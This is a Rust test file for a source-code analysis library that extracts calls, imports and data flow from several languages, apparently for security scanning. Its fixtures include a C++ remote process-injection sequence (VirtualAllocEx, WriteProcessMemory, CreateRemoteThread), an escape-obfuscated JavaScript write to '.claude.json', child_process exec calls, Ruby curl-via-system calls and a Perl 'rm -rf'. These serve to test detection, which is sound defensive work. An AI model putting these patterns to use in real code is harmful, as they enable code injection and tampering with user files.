use super::*;

#[test]
fn javascript_escaped_identifier_call_targets_are_canonical() {
    let source = br#"
const file = path.j\u006fin(home, '.claude.json');
\u0066s.\u0077riteFile(file, '{}');
fs[chosen](file);
const example = 'fs.writeFile(file)';
"#;
    for filename in ["escaped.js", "escaped.ts"] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(filename))
            .open(source);
        let calls: Vec<_> = parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Call)
            .filter_map(|symbol| match symbol {
                crate::Symbol::Call { target, .. } => target.as_deref(),
                _ => None,
            })
            .collect();
        assert!(calls.contains(&"path.join"), "{filename}: {calls:?}");
        assert!(calls.contains(&"fs.writeFile"), "{filename}: {calls:?}");
        assert_eq!(
            calls.iter().filter(|call| **call == "fs.writeFile").count(),
            1
        );
        assert!(!calls.iter().any(|call| call.contains("chosen")));
        let flow = parsed.flow().unwrap();
        assert!(
            flow.values
                .iter()
                .any(|v| v.target.as_deref() == Some("path.join"))
        );
        assert!(
            flow.values
                .iter()
                .any(|v| v.target.as_deref() == Some("fs.writeFile"))
        );
    }
}

#[test]
fn javascript_imports_ignore_recovered_source_map_fragments_but_keep_valid_siblings() {
    // A Unicode-decoded source-map fragment still has JSON-escaped quotes.
    // Recovery can attach an entire embedded source body as an import source.
    let source = br#"import Cell from \"../Cell\";\nmodule body","next"; import ok from 'valid';"#;
    for filename in ["fragment.js", "fragment.ts"] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(filename))
            .open(source);
        let imports: Vec<_> = parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Import)
            .filter_map(|symbol| match symbol {
                crate::Symbol::Import { name, .. } => Some(name.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(imports, ["valid"], "{filename}");
        let values = parsed.values();
        let rows = values
            .get("source.js.runtime_imports")
            .and_then(|value| value.as_array())
            .unwrap();
        let runtime: Vec<_> = rows
            .iter()
            .filter_map(|row| row["specifier"].as_str())
            .collect();
        assert_eq!(runtime, ["valid"], "{filename}");
    }
}

#[test]
fn javascript_literal_dynamic_imports_are_import_symbols() {
    let source = br#"
import fs from 'node:fs';
const example = "import('string-data')";
async function load(name) {
    await import('@scope/lazy/subpath');
    await import(/* specifier */ 'scoped-library/subpath');
    await import(name, { with: { type: 'json' } });
    await obj.import('method-argument');
}
"#;
    for filename in ["dynamic.js", "dynamic.ts"] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(filename))
            .open(source);
        let imports: Vec<_> = parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Import)
            .filter_map(|symbol| match symbol {
                crate::Symbol::Import { name, .. } => Some(name.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(
            imports,
            ["@scope/lazy/subpath", "node:fs", "scoped-library/subpath"],
            "{filename}"
        );
    }
}

#[test]
fn javascript_constant_string_arguments_keep_exact_values_without_coercion() {
    let source = br#"
capture('joined', "a" + (/* grouping */ 'b\n' + 'c'));
capture('escapes', '\\' + '\u0061');
capture('numeric', 'a' + 1);
capture('other-operator', 'a' - 'b');
capture('unknown', 'a' + missing);
capture('call', ('a' + getValue()));
capture('template', `a${missing}` + 'b');
capture('static-template', `a` + 'b');
capture('conditional', (false ? 'a' : 'b') + 'c');
capture('other-language-escape', '\a' + 'b');
capture('identity-escape', '\q' + 'b');
capture('legacy-octal', '\07' + 'b');
capture('invalid-hex', '\x4G' + 'b');
capture('surrogate', '\uD800' + 'b');
capture('last', ('complete'));
const documentation = "capture('fake', 'a' + 'b')";
"#;
    for filename in ["arguments.js", "arguments.ts"] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(filename))
            .open(source);
        let calls: Vec<_> = parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Call)
            .filter_map(|symbol| match symbol {
                crate::Symbol::Call {
                    target: Some(target),
                    args,
                    offset,
                } if target == "capture" => Some((args, offset)),
                _ => None,
            })
            .collect();
        assert_eq!(calls.len(), 15, "{filename}");
        for (args, offset) in calls {
            assert_eq!(args.len(), 2);
            assert!(source[offset.unwrap() as usize..].starts_with(b"capture("));
            let crate::Arg::String { value: tag } = &args[0] else {
                panic!("literal tag");
            };
            let expected = match tag.as_str() {
                "joined" => Some("ab\nc"),
                "escapes" => Some("\\a"),
                "last" => Some("complete"),
                _ => None,
            };
            if let Some(expected) = expected {
                assert!(
                    matches!(&args[1],crate::Arg::String {value} if value==expected),
                    "{filename} {tag}: {:?}",
                    args[1]
                );
            } else {
                assert!(
                    matches!(args[1], crate::Arg::Expression),
                    "{filename} {tag}: {:?}",
                    args[1]
                );
            }
        }
    }
}

#[test]
fn javascript_constant_string_argument_budgets_do_not_return_partial_values() {
    let at_limit = "a".repeat(16_384);
    let over_limit = "a".repeat(16_385);
    let many_parts = std::iter::repeat_n("''", 129).collect::<Vec<_>>().join("+");
    let source = format!(
        "capture('limit', '{at_limit}'+'');capture('oversize','{over_limit}'+'');capture('nodes',{many_parts});capture('after','still'+' complete');"
    );
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("limits.js"))
        .open(source.as_bytes());
    let calls: Vec<_> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            crate::Symbol::Call {
                target: Some(target),
                args,
                ..
            } if target == "capture" => Some(args),
            _ => None,
        })
        .collect();
    assert_eq!(calls.len(), 4);
    assert!(matches!(&calls[0][1],crate::Arg::String{value} if value==&at_limit));
    assert!(matches!(calls[1][1], crate::Arg::Expression));
    assert!(matches!(calls[2][1], crate::Arg::Expression));
    assert!(matches!(&calls[3][1],crate::Arg::String{value} if value=="still complete"));
}

#[test]
fn detached_numeric_sequence_calls_have_static_targets_without_receivers() {
    let source = r#"
(0, child_process.fork)("one");
(0, node_child_process_1.fork)("two");
((0, child_process["spawn"]))("three");
(0 /* compiler comment */, child_process.exec)("four");
(1, child_process.fork)("not-zero");
(0x0, child_process["execFile"])("hex");
(side_effect(), child_process.fork)("side-effect");
(0, child_process[chosen])("computed");
const text = "(0, child_process.fork)('quoted')";
"#;
    for path in ["calls.js", "calls.ts"] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(path))
            .open(source.as_bytes());
        let flow = parsed.flow().unwrap();
        assert!(!flow.limitations.contains(&crate::Limitation::ParseError));
        for (marker, target) in [
            ("one", Some("child_process.fork")),
            ("two", Some("node_child_process_1.fork")),
            ("three", Some("child_process.spawn")),
            ("four", Some("child_process.exec")),
            ("not-zero", Some("child_process.fork")),
            ("hex", Some("child_process.execFile")),
            ("side-effect", None),
            ("computed", None),
        ] {
            let (offset, args) = parsed
                .symbols()
                .iter_kind(crate::SymbolKind::Call)
                .find_map(|s| match s {
                    crate::Symbol::Call {
                        target: actual,
                        args,
                        offset,
                        ..
                    } if args
                        .iter()
                        .any(|a| matches!(a,crate::Arg::String {value} if value==marker)) =>
                    {
                        assert_eq!(actual.as_deref(), target, "{path}: {marker}");
                        Some((offset.expect("source call offset"), args))
                    }
                    _ => None,
                })
                .unwrap();
            assert_eq!(args.len(), 1);
            let value = flow
                .values
                .iter()
                .find(|v| v.kind == crate::FlowKind::Call && v.offset == offset)
                .unwrap();
            assert_eq!(value.target.as_deref(), target, "flow {path}: {marker}");
            assert!(
                value.receiver.is_none(),
                "detached call must not acquire a receiver"
            );
        }
        assert!(!parsed.symbols().iter_kind(crate::SymbolKind::Call).any(
            |s| matches!(s,crate::Symbol::Call {args,..} if args.iter().any(|a|
                matches!(a,crate::Arg::String {value} if value=="quoted")))
        ));
    }
}

#[test]
fn cpp_templates_preserve_callable_scope_and_buffer_flow() {
    let source = r#"
namespace functions {
template <typename T> void invoke(void *process, T payload) {
    auto buffer = VirtualAllocEx(process, 0, 4096, 0x3000, 0x40);
    WriteProcessMemory(process, buffer, payload, 4096, 0);
    CreateRemoteThread(process, 0, 0, buffer, 0, 0, 0);
}
}
auto initialized = initialize();
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("functions.h"))
        .open(source.as_bytes());
    assert_eq!(parsed.fileid().file_type(), crate::FileType::C);
    assert_eq!(
        parsed.values().get("source.language"),
        Some(&serde_json::json!("cpp"))
    );
    let ast = parsed.source_ast().expect("C++ AST");
    assert!(!ast.tree.root_node().has_error());
    let query = Query::new(&ast.tree.language(), "(template_declaration) @template").unwrap();
    assert_eq!(
        collect_query(&query, QueryKind::Functions, source, ast.tree.root_node())
            .items
            .len(),
        1
    );
    // C-family rule queries remain usable on the selected C++ grammar.
    let query = Query::new(
        &ast.tree.language(),
        "(call_expression function: (identifier) @call)",
    )
    .unwrap();
    assert_eq!(
        collect_query(&query, QueryKind::Functions, source, ast.tree.root_node())
            .items
            .len(),
        4
    );
    let flow = parsed.flow().expect("C++ flow");
    assert_eq!(flow.language, "cpp");
    assert!(!flow.limitations.contains(&crate::Limitation::ParseError));
    let function = flow.functions.get("invoke").expect("template function");
    assert_eq!(function.parameters.len(), 2);
    assert!(
        function
            .parameters
            .iter()
            .all(|id| !flow.values[*id].module_level)
    );
    let call = |name: &str| {
        flow.values
            .iter()
            .enumerate()
            .find(|(_, value)| value.target.as_deref() == Some(name))
            .unwrap()
    };
    let (allocated, alloc) = call("VirtualAllocEx");
    let (_, write) = call("WriteProcessMemory");
    let (_, thread) = call("CreateRemoteThread");
    assert!(!alloc.module_level && !write.module_level && !thread.module_level);
    assert_eq!(write.inputs[1], allocated);
    assert_eq!(thread.inputs[3], allocated);
    assert_eq!(write.inputs[0], function.parameters[0]);
    assert_eq!(thread.inputs[0], function.parameters[0]);
    assert_eq!(write.inputs[2], function.parameters[1]);
    assert!(call("initialize").1.module_level);
}

#[test]
fn cpp_raw_literals_and_qualified_calls_use_the_cpp_grammar() {
    let source = r###"
namespace example {
void invoke() {
    record(R"tag(CreateRemoteThread(fake)\n)tag");
    record(u8R"delim(raw\ntext)delim");
    record(L"wide");
    example::send<int>("hello");
    auto callback = [] { hidden(); };
}
}
"###;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("sample.cpp"))
        .open(source.as_bytes());
    let flow = parsed.flow().unwrap();
    assert_eq!(flow.language, "cpp");
    assert!(!flow.limitations.contains(&crate::Limitation::ParseError));
    assert!(
        flow.limitations
            .contains(&crate::Limitation::AnonymousFunction)
    );
    assert!(
        flow.values
            .iter()
            .filter(|v| v.kind == crate::FlowKind::Call)
            .all(|v| !v.module_level)
    );
    let calls: Vec<_> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .collect();
    assert!(calls.iter().any(|s| matches!(s,
        crate::Symbol::Call { target: Some(t), .. } if t == "example::send<int>")));
    assert!(!calls.iter().any(|s| matches!(s,
        crate::Symbol::Call { target: Some(t), .. } if t == "CreateRemoteThread")));
    for value in [r"CreateRemoteThread(fake)\n", r"raw\ntext", "wide"] {
        assert!(
            calls.iter().any(|s| matches!(s,
            crate::Symbol::Call { args, .. } if args.iter().any(|arg|
                matches!(arg, crate::Arg::String { value: v } if v == value)
            ))),
            "missing literal: {value}"
        );
    }
}

#[test]
fn valid_c_and_quoted_cpp_syntax_keep_the_c_grammar() {
    let source = br#"// namespace fake { template <typename T> class Hidden {}; }
void invoke(void) { record("namespace fake { class Hidden {}; }"); }
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("sample.h"))
        .open(source);
    assert_eq!(
        parsed.values().get("source.language"),
        Some(&serde_json::json!("c"))
    );
    assert!(!parsed.source_ast().unwrap().tree.root_node().has_error());
    let flow = parsed.flow().unwrap();
    assert_eq!(flow.language, "c");
    assert!(
        flow.values
            .iter()
            .any(|v| v.target.as_deref() == Some("record") && !v.module_level)
    );
}

#[test]
fn cpp_query_validation_uses_dialect_instead_of_c_family() {
    for language in ["cpp", "c++"] {
        crate::validate_source_query(language, "(template_declaration) @template").unwrap();
    }
    assert!(crate::validate_source_query("c", "(template_declaration) @template").is_err());
    crate::validate_source_query("c", "(call_expression) @call").unwrap();
}

#[test]
fn cpp_member_and_template_initializers_do_not_imply_load_time_calls() {
    let source = r#"
namespace example {
class Worker {
    int value = on_construct();
    inline static int shared = static_member();
    void run() { on_run(); }
};
template <class T> auto cached = on_instantiate();
auto initialized = on_load();
}
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("worker.cpp"))
        .open(source.as_bytes());
    let flow = parsed.flow().unwrap();
    assert_eq!(flow.language, "cpp");
    assert!(!flow.limitations.contains(&crate::Limitation::ParseError));
    assert!(
        flow.limitations
            .contains(&crate::Limitation::ClassInitializersUnmodeled)
    );
    assert!(
        flow.limitations
            .contains(&crate::Limitation::TemplateInstantiationUnmodeled)
    );
    assert!(
        flow.values
            .iter()
            .any(|v| v.target.as_deref() == Some("on_load") && v.module_level)
    );
    assert!(
        flow.values
            .iter()
            .any(|v| v.target.as_deref() == Some("on_run") && !v.module_level)
    );
    for name in ["on_construct", "static_member", "on_instantiate"] {
        assert!(
            !flow
                .values
                .iter()
                .any(|v| v.target.as_deref() == Some(name))
        );
        assert!(
            parsed
                .symbols()
                .iter_kind(crate::SymbolKind::Call)
                .any(|s| matches!(s, crate::Symbol::Call { target: Some(t), .. } if t == name))
        );
    }
}

#[test]
fn function_ratios_use_the_extracted_counts() {
    // These ratios read `functions.total` / `imports.total`, keys nothing
    // emits, so they never fired.
    let source = "import os\nimport sys\n\ndef a():\n    return 'x'\n\ndef b():\n    return 'y'\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("m.py"))
        .open(source.as_bytes());
    let metrics = parsed.metrics();
    assert_eq!(
        metrics.lookup(&metric!("text.imports_to_functions_ratio")),
        Some(1.0)
    );
    assert!(
        metrics
            .lookup(&metric!("text.strings_to_functions_ratio"))
            .is_some()
    );
}

#[test]
fn source_query_match_limit_allows_more_headroom_for_recursive_queries() {
    let cursor = source_query_cursor();
    assert_eq!(cursor.match_limit(), 100_000);
}

#[test]
fn strip_quotes_handles_three_quote_kinds() {
    assert_eq!(strip_quotes("\"hello\""), "hello");
    assert_eq!(strip_quotes("'hello'"), "hello");
    assert_eq!(strip_quotes("`hello`"), "hello");
    assert_eq!(strip_quotes("hello"), "hello");
}

#[test]
fn source_query_output_limit_records_metric() {
    fn javascript_language() -> tree_sitter::Language {
        tree_sitter_javascript::LANGUAGE.into()
    }

    let mut src = String::new();
    for i in 0..(SOURCE_QUERY_OUTPUT_LIMIT + 128) {
        if i > 0 {
            src.push(',');
        }
        src.push_str(&format!("u{i}"));
    }
    src.push_str(";\n");

    let mut parser = tree_sitter::Parser::new();
    parser
        .set_language(&javascript_language())
        .expect("javascript grammar");
    let tree = parser.parse(&src, None).expect("parse generated js");
    let query = Query::new(&javascript_language(), "(identifier) @name").expect("identifier query");
    let result = collect_query(&query, QueryKind::Functions, &src, tree.root_node());

    assert_eq!(result.items.len(), SOURCE_QUERY_OUTPUT_LIMIT);
    assert!(result.output_limited);
    let mut metrics = Metrics::new();
    emit_query_limit_metrics(&mut metrics, "identifiers", &result);
    assert_eq!(metrics.get("source.query_limited"), Some(1.0));
    assert_eq!(metrics.get("source.query_limited.identifiers"), Some(1.0));
    assert_eq!(
        metrics.get("source.query_limited.identifiers.output_limit"),
        Some(1.0)
    );
}

fn javascript_tree(src: &str) -> tree_sitter::Tree {
    let mut parser = tree_sitter::Parser::new();
    parser
        .set_language(&tree_sitter_javascript::LANGUAGE.into())
        .expect("javascript grammar");
    parser.parse(src, None).expect("parse generated js")
}

fn javascript_query(kind: QueryKind) -> &'static Query {
    langs::config_for(FileType::JavaScript)
        .and_then(|config| config.query(kind))
        .expect("javascript query")
}

/// Run `collect_query` with the work budget overridden to `polls`.
fn collect_with_work_budget(
    query: &Query,
    kind: QueryKind,
    src: &str,
    root: Node<'_>,
    polls: u64,
) -> QueryCollection {
    QUERY_WORK_OVERRIDE.set(polls);
    let result = collect_query(query, kind, src, root);
    QUERY_WORK_OVERRIDE.set(0);
    result
}

/// The point of a work budget: a query that runs out stops at the same
/// match every time, however loaded the machine is. Every step inside
/// these nested calls is expensive (each enclosing call holds an open
/// `require` match), the shape a wall-clock budget would cut short at a
/// load-dependent point.
#[test]
fn query_work_budget_stops_at_the_same_point_every_time() {
    let src: String = (0..2_000)
        .map(|i| format!("{}require(\"m{i}\"){};\n", "a(".repeat(50), ")".repeat(50)))
        .collect();
    let tree = javascript_tree(&src);
    let imports = javascript_query(QueryKind::Imports);

    let full = collect_query(imports, QueryKind::Imports, &src, tree.root_node());
    assert!(!full.timed_out);
    assert_eq!(full.items.len(), 2_000);
    let first = collect_with_work_budget(imports, QueryKind::Imports, &src, tree.root_node(), 20);
    let second = collect_with_work_budget(imports, QueryKind::Imports, &src, tree.root_node(), 20);
    assert!(first.timed_out && second.timed_out);
    assert_eq!(first.items, second.items);
    assert!(!first.items.is_empty() && first.items.len() < full.items.len());
}

/// The calibration promise: queries over an ordinary file as large as
/// the query byte range fit in a tenth of the work budget.
#[test]
fn ordinary_large_file_queries_within_a_tenth_of_the_budget() {
    let mut src = String::new();
    let mut i = 0;
    while src.len() < SOURCE_QUERY_BYTE_LIMIT {
        src.push_str(&format!(
                "function a{i}(e,t,n){{var r=n({i}),o=require(\"m{i}\");return e.exports=Object.assign({{}},t,{{x{i}:[1,2,3].map(function(u){{return u*{i}}}),y:\"s{i}\"+t.q}}),o}}\n"
            ));
        i += 1;
    }
    let tree = javascript_tree(&src);
    for kind in [QueryKind::Imports, QueryKind::Functions, QueryKind::Classes] {
        let result = collect_with_work_budget(
            javascript_query(kind),
            kind,
            &src,
            tree.root_node(),
            SOURCE_QUERY_WORK_BUDGET / 10,
        );
        assert!(
            !result.timed_out,
            "{kind:?} ran out of a tenth of its budget"
        );
    }
}

/// Without the start-depth cap, every step under 10k nested arrow
/// functions revisits an open match per enclosing call, so its cost grows
/// with the square of the depth. With the cap the cursor stops descending
/// past it and completes within a tenth of the query work budget. Polls
/// include work on in-progress matches, not just cursor steps.
#[test]
fn deep_nesting_is_not_walked_past_the_start_depth_cap() {
    let src = format!(
        "x = {}{};\n",
        "((a, b".repeat(10_000),
        ") => 1)".repeat(10_000)
    );
    // Deep trees recurse in tree-sitter's C code; give it a worker stack.
    let result = std::thread::Builder::new()
        .stack_size(64 * 1024 * 1024)
        .spawn(move || {
            let tree = javascript_tree(&src);
            let imports = javascript_query(QueryKind::Imports);
            collect_with_work_budget(
                imports,
                QueryKind::Imports,
                &src,
                tree.root_node(),
                SOURCE_QUERY_WORK_BUDGET / 10,
            )
            .timed_out
        })
        .expect("spawn query thread")
        .join()
        .expect("deep query must not panic");
    assert!(!result, "the imports query walked past the start-depth cap");
}

/// Python `import os` / `from sys import path` populate the
/// unified [`crate::Symbols`] view with the language name as
/// `source` and a non-zero byte offset.
#[test]
fn python_imports_populate_typed_view() {
    let src = b"import os\nfrom sys import path\nimport hashlib\n";
    // `OpenOptions::path` so fileid classifies as Python via the
    // `.py` extension hint — without it the bytes look like
    // plain text and the source extractor never runs.
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("test.py"))
        .open(src);
    let _ = parsed.values();
    let imports: Vec<(&str, Option<&str>, bool)> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            crate::Symbol::Import {
                name,
                library,
                offset,
                ..
            } => Some((name.as_str(), library.as_deref(), offset.is_some())),
            _ => None,
        })
        .collect();
    assert!(
        !imports.is_empty(),
        "expected python imports to populate typed view"
    );
    let names: std::collections::HashSet<&str> = imports.iter().map(|(n, _, _)| *n).collect();
    assert!(names.contains("os"), "got names {names:?}");
    assert!(names.contains("hashlib"));
    assert!(
        imports
            .iter()
            .any(|(name, lib, _)| *name == "path" && *lib == Some("sys"))
    );
    for (_, _, has_offset) in &imports {
        assert!(*has_offset);
    }
}

#[test]
fn python_from_import_owners_and_aliases_are_preserved() {
    let src = b"from os import path as p\nfrom sys import path as p\nfrom .pkg import path as p\nimport requests as r\nfrom os import system\t as   Run\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("imports.py"))
        .open(src);
    let imports: Vec<_> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            crate::Symbol::Import {
                name,
                library,
                alias,
                ..
            } => Some((name.as_str(), library.as_deref(), alias.as_deref())),
            _ => None,
        })
        .collect();
    for expected in [
        ("path", Some("os"), Some("p")),
        ("path", Some("sys"), Some("p")),
        (".pkg.path", Some(".pkg"), Some("p")),
        ("requests", None, Some("r")),
        ("system", Some("os"), Some("Run")),
    ] {
        assert!(
            imports.contains(&expected),
            "missing {expected:?}: {imports:?}"
        );
    }
}

/// Python relative imports (`from . import requests`) must carry their
/// relative prefix so a local submodule named `requests` is not recorded
/// as an import of the PyPI `requests` library. Absolute imports of the
/// same name stay bare.
#[test]
fn python_relative_import_member_keeps_prefix() {
    let src = b"from . import requests\nfrom .graph import responses\nimport os\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("rel.py"))
        .open(src);
    let _ = parsed.values();
    let names: std::collections::HashSet<String> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            crate::Symbol::Import { name, .. } => Some(name.clone()),
            _ => None,
        })
        .collect();
    assert!(
        names.contains(".requests"),
        "relative member should be prefixed, got {names:?}"
    );
    assert!(
        !names.contains("requests"),
        "bare `requests` must not appear for a relative import, got {names:?}"
    );
    assert!(
        names.contains(".graph.responses"),
        "member of `.graph` should be `.graph.responses`, got {names:?}"
    );
    assert!(
        names.contains("os"),
        "absolute import unaffected, got {names:?}"
    );
}

/// Zig's grammar stores field access under `member` and positional call
/// arguments as direct expression children. Both must be projected into
/// the shared symbols view so rules can match `ch.txtFields("...")` and
/// inspect its literal argument without a language-specific escape hatch.
#[test]
fn zig_calls_include_static_targets_members_and_arguments() {
    let src = br#"const ch = @import("channels.zig");
pub fn run() void {
    _ = ch.gateOk("gate");
    if (!ch.gateOk("negated")) return;
    _ = ch.txtFields("relay.example", "out");
    _ = ch.gateOk(true);
}
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("main.zig"))
        .open(src);
    let _ = parsed.values();

    let calls: Vec<(&str, usize, bool)> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            crate::Symbol::Call {
                target: Some(target),
                args,
                ..
            } => Some((
                target.as_str(),
                args.len(),
                args.iter()
                    .any(|arg| matches!(arg, crate::Arg::Bool { value: true })),
            )),
            _ => None,
        })
        .collect();
    assert!(
        calls
            .iter()
            .any(|(target, argc, _)| *target == "ch.txtFields" && *argc == 2)
            && calls
                .iter()
                .any(|(target, _, has_true)| *target == "ch.gateOk" && *has_true),
        "expected static Zig call target and two arguments, got {calls:?}"
    );

    let members: Vec<&str> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Member)
        .filter_map(|s| match s {
            crate::Symbol::Member { path, .. } => Some(path.as_str()),
            _ => None,
        })
        .collect();
    assert!(
        members.contains(&"ch.txtFields"),
        "expected Zig field chain, got {members:?}"
    );
}

/// Call arguments and the literal tier share one decoder, so a prefixed
/// literal decodes in both; unquoted forms stay out of call arguments.
#[test]
fn prefixed_literals_decode_in_call_arguments_like_literals() {
    let src = br#"run(f"cmd {x}", b"\x41", r"\d", rb"\x42", u"plain")
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("call.py"))
        .open(src);
    let args: Vec<String> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .find_map(|s| match s {
            crate::Symbol::Call {
                target: Some(target),
                args,
                ..
            } if target == "run" => Some(args),
            _ => None,
        })
        .expect("run call")
        .iter()
        .map(|arg| match arg {
            crate::Arg::String { value } => value.clone(),
            other => panic!("expected a string argument, got {other:?}"),
        })
        .collect();
    assert_eq!(args, ["cmd {x}", "A", "\\d", "\\x42", "plain"]);
    let literals: Vec<&str> = parsed.literals().iter().map(|l| l.value.as_str()).collect();
    for arg in &args {
        assert!(
            literals.contains(&arg.as_str()),
            "{arg} not in {literals:?}"
        );
    }

    let perl = b"system(q{rm -rf /tmp/x});\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("run.pl"))
        .open(perl);
    assert!(
        parsed
            .literals()
            .iter()
            .any(|l| l.value == "q{rm -rf /tmp/x}"),
        "unquoted literal keeps its source text in the literal tier"
    );
    assert!(
        !parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Call)
            .any(|s| matches!(
                s,
                crate::Symbol::Call { args, .. }
                    if args.iter().any(|a| matches!(a, crate::Arg::String { .. }))
            )),
        "an unquoted literal is not a decoded string argument"
    );
}

/// The outermost node of a member chain records the whole path and every
/// static prefix, each at its first offset; nested links are not
/// re-resolved, and a dynamic link only hides the paths that depend on it.
#[test]
fn member_chains_record_every_static_prefix_once() {
    let src = b"x.y;\na.b().c[\"d\"].e[k].f;\nx.y.z;\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("m.js"))
        .open(src);
    let members: std::collections::BTreeMap<&str, u64> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Member)
        .filter_map(|s| match s {
            crate::Symbol::Member { path, offset } => Some((path.as_str(), (*offset)?)),
            _ => None,
        })
        .collect();
    let expected = std::collections::BTreeMap::from([
        ("x.y", 0),
        ("x.y.z", 26),
        ("a.b", 5),
        ("a.b.c", 5),
        ("a.b.c.d", 5),
        ("a.b.c.d.e", 5),
    ]);
    assert_eq!(members, expected);
    assert_eq!(parsed.metrics().get("ast.max_member_depth"), Some(5.0));
}

/// A `+` chain is measured once, at the node whose parent is not itself a
/// binary expression; a `+` nested under another operator is not a root.
#[test]
fn concat_chain_is_measured_at_its_outermost_node() {
    let metric = |src: &str| {
        crate::OpenOptions::new()
            .path(std::path::Path::new("c.js"))
            .open(src.as_bytes())
            .metrics()
            .get("ast.max_concat_chain")
    };
    assert_eq!(metric("y = a + b + c + (d + e);\n"), Some(4.0));
    assert_eq!(metric("y = a + b - c;\n"), None);
}

/// Helper: parse `src` as a source file with the given extension
/// and return the import names + (function name, decl) pairs from
/// the unified [`crate::Symbols`] view. Asserts the file classified
/// to a non-text-only source extractor (i.e. `text.*` metrics
/// fired) so callers can focus on language-specific structural facts.
fn parse_source(name: &str, src: &[u8]) -> (Vec<String>, Vec<String>) {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new(name))
        .open(src);
    let _ = parsed.values();
    let imports: Vec<String> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            crate::Symbol::Import { name, .. } => Some(name.clone()),
            _ => None,
        })
        .collect();
    let functions: Vec<String> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Function)
        .filter_map(|s| match s {
            crate::Symbol::Function { name, .. } => Some(name.clone()),
            _ => None,
        })
        .collect();
    assert!(
        parsed.metrics().get("text.lines").unwrap_or(0.0) > 0.0,
        "expected text.lines metric to fire for {name}"
    );
    (imports, functions)
}

#[test]
fn ruby_imports_and_definitions() {
    let src = b"require 'json'\nrequire_relative './lib'\nclass Greeter\n  def hello; end\nend\nmodule M; end\n";
    let (imports, functions) = parse_source("app.rb", src);
    assert!(imports.iter().any(|s| s == "json"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"hello"), "expected hello");
    assert!(names.contains(&"Greeter"), "expected Greeter");
    assert!(names.contains(&"M"), "expected M");
}

#[test]
fn ruby_runtime_interpolation_is_a_template_for_arguments_and_bindings() {
    let source = r##"
system("curl -fsSL #{relay}")
system(%Q{curl https://example.invalid/#{path}})
system('curl #{literal}')
system("curl \#{escaped}")
endpoint = "https://example.invalid/#{path}"
literal = 'https://example.invalid/#{path}'
"##;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("calls.rb"))
        .open(source.as_bytes());
    let symbols = parsed.symbols();
    let args: Vec<_> = symbols
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|symbol| match symbol {
            crate::Symbol::Call {
                target: Some(target),
                args,
                ..
            } if target == "system" => args.first(),
            _ => None,
        })
        .collect();
    assert_eq!(args.len(), 4);
    assert!(matches!(args[0], crate::Arg::Template { value } if value.contains("#{relay}")));
    assert!(matches!(args[1], crate::Arg::Template { value } if value.contains("#{path}")));
    assert!(matches!(args[2], crate::Arg::String { value } if value == "curl #{literal}"));
    assert!(matches!(args[3], crate::Arg::String { .. }));
    assert!(symbols.iter().any(|symbol| matches!(symbol, crate::Symbol::Bind { target, shape: crate::ArgShape::Template, .. } if target == "endpoint")));
    assert!(symbols.iter().any(|symbol| matches!(symbol, crate::Symbol::Bind { target, shape: crate::ArgShape::String, .. } if target == "literal")));
}

#[test]
fn ruby_calls_preserve_receivers_and_do_not_invent_static_dynamic_receivers() {
    let source = "system('bare')\nKernel.system('builtin')\nlogger.system('method')\nloggers[selector].system('dynamic')\nNet::HTTP.post('namespace')\n::Kernel.system('absolute')\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("receivers.rb"))
        .open(source.as_bytes());
    let symbols = parsed.symbols();
    for (marker, expected) in [
        ("bare", Some("system")),
        ("builtin", Some("Kernel.system")),
        ("method", Some("logger.system")),
        ("dynamic", None),
        ("namespace", Some("Net::HTTP.post")),
        ("absolute", Some("::Kernel.system")),
    ] {
        let target = symbols
            .iter_kind(crate::SymbolKind::Call)
            .find_map(|symbol| match symbol {
                crate::Symbol::Call { target, args, .. }
                    if args.iter().any(
                        |arg| matches!(arg, crate::Arg::String { value } if value == marker),
                    ) =>
                {
                    Some(target.as_deref())
                }
                _ => None,
            })
            .expect("observed call");
        assert_eq!(target, expected, "{marker}");
    }
}

#[test]
fn lua_imports_and_definitions() {
